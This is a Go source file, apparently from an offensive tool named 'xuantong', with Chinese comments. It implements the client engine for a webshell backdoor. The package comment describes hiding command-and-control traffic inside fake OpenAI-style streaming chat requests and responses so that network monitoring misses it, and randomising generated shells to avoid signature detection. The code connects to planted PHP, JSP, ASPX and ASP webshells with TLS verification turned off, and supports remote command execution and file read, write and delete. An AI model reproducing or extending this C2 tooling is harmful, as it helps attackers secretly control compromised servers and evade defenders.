// Package xt 是 xuantong_webshell 引擎。
//
// 它是玄同自己的 webshell 引擎与后门协议，和哥斯拉没有代码/密码学复用：传统
// webshell 的 POST 表单/裸字节/特征 header 全部不要，整条 HTTP 通道改造成
// **OpenAI 风格的大模型流式对话**——
//
//	POST <马地址>   （普通对话请求）
//	{"model":"gpt-4o-mini","messages":[…多轮对话…],"stream":true}
//
//	响应是标准 text/event-stream：
//	data: {"choices":[{"delta":{"content":"…"}}]}
//	data: [DONE]
//
// C2 指令藏在最后一条 user 消息的 content 里（base64 符号流密码，见 codec.go），
// 执行结果藏在响应事件流的 delta.content 里逐段返回。中间设备看到的就是「一次
// 普通的大模型流式对话」：JSON 请求、SSE 响应、正常的模型名与 SDK 头。
//
// 与哥斯拉引擎没有任何代码或密码学复用：线协议用 xuantong 自有的 XT 符号流密码
// （见 codec.go 的 CryptText），生成器每次重新随机化标识符与字符串表、插入垃圾
// 代码，产物里不出现哥斯拉的 XOR 套路、loader 结构或特征串。每次请求现场执行
// ops（info/exec/ls/read/write/size/del/mkdir/mv），不依赖加密器与 payload 下发。
package xt

import (
	"context"
	"fmt"
	"strings"
	"time"

	"xuantong/webshelllistener/engines"
)

// Engine 是 xuantong_webshell 引擎。
type Engine struct {
	// Timeout 单次 RPC 超时。
	Timeout time.Duration
}

// New 创建引擎。
func New() *Engine { return &Engine{Timeout: 20 * time.Second} }

// Name 返回引擎标识（与 Host.Engine、code_type 前缀对应）。
func (e *Engine) Name() string { return "xuantong_webshell" }

// Caps 自述能力：四种脚本都实现分片文件面（read/write/size 三个 op）。
func (e *Engine) Caps() []string { return []string{engines.CapFileStream} }

// Usage 返回 add 指令里的用法文本。
func (e *Engine) Usage() string {
	return "xt-host-add <addr> <key16> [lang] [remark]"
}

// DetectLang 从地址后缀或显式 lang 推断脚本类型（php/jsp/aspx/asp）。
func DetectLang(addr, lang string) (string, error) {
	if l := normalizeLang(lang); l != "" {
		return l, nil
	}
	a := strings.ToLower(strings.TrimSpace(addr))
	switch {
	case strings.HasSuffix(a, ".jsp"), strings.HasSuffix(a, ".jspx"), strings.HasSuffix(a, ".jspf"):
		return "jsp", nil
	case strings.HasSuffix(a, ".aspx"), strings.HasSuffix(a, ".ashx"), strings.HasSuffix(a, ".asmx"):
		return "aspx", nil
	case strings.HasSuffix(a, ".asp"), strings.HasSuffix(a, ".asa"):
		return "asp", nil
	case strings.HasSuffix(a, ".php"), strings.HasSuffix(a, ".phtml"), strings.Contains(a, ".php?"):
		return "php", nil
	}
	return "", nil
}

// normalizeLang 归一脚本类型；jspx/ashx 变体归到对应语言。
func normalizeLang(s string) string {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "php", "php3", "php4", "php5", "phtml":
		return "php"
	case "jsp", "jspx", "jspf":
		return "jsp"
	case "aspx", "ashx", "asmx", "ascx":
		return "aspx"
	case "asp", "asa":
		return "asp"
	}
	return ""
}

// Open 建立到目标马的会话：先发一条最普通的「对话」验证链路与密钥。
func (e *Engine) Open(ctx context.Context, h *engines.Host) (engines.Session, error) {
	if strings.TrimSpace(h.Addr) == "" {
		return nil, fmt.Errorf("缺少马地址")
	}
	lang, err := DetectLang(h.Addr, h.Cred.Codec)
	if err != nil {
		return nil, err
	}
	if lang == "" {
		return nil, fmt.Errorf("无法从地址判断脚本类型，请在连接时显式指定 php/jsp/aspx/asp")
	}
	if err := ValidateKey(h.Cred.Key); err != nil {
		return nil, err
	}
	timeout := e.Timeout
	if timeout <= 0 {
		timeout = 20 * time.Second
	}
	cli, err := NewClient(Config{
		URL:      h.Addr,
		Key:      h.Cred.Key,
		Timeout:  timeout,
		Insecure: true,
		Debug:    debugEnabled(),
	})
	if err != nil {
		return nil, err
	}
	s := &session{c: cli, lang: lang, block: blockLimit(lang), encoding: h.Cred.Encoding}
	if _, err := s.call(ctx, "ping"); err != nil {
		return nil, fmt.Errorf("连接失败（对话通道未按预期响应）：%w", err)
	}
	return s, nil
}

// ParseArgs 解析 xt 的连接参数：
//
//	xt-host-add <addr> <key16> [lang] [remark]
//
// 密钥是 16 位线协议密钥（与哥斯拉 md5(secretKey)[:16] 派生后的 key16 同形），
// 同时充当伪装对话里的 API Key 派生源；脚本类型缺省按地址后缀推断。
func (e *Engine) ParseArgs(args []string) (engines.Credentials, string, error) {
	if len(args) < 2 {
		return engines.Credentials{}, "", fmt.Errorf("用法: %s", e.Usage())
	}
	addr := strings.TrimSpace(args[0])
	key := strings.TrimSpace(args[1])
	if addr == "" {
		return engines.Credentials{}, "", fmt.Errorf("缺少马地址")
	}
	if err := ValidateKey(key); err != nil {
		return engines.Credentials{}, "", err
	}
	cred := engines.Credentials{Key: key}
	rest := args[2:]
	if len(rest) > 0 {
		if l := normalizeLang(rest[0]); l != "" {
			cred.Codec = l
			rest = rest[1:]
		}
	}
	remark := strings.Join(rest, " ")
	return cred, remark, nil
}

// blockLimit 是单次分片字节数：IIS 经典 ASP 的请求体上限最小，其余语言放宽。
func blockLimit(lang string) int {
	switch lang {
	case "asp":
		return 64 * 1024
	case "jsp", "aspx":
		return 128 * 1024
	default:
		return 256 * 1024
	}
}

func init() { engines.Register(New()) }
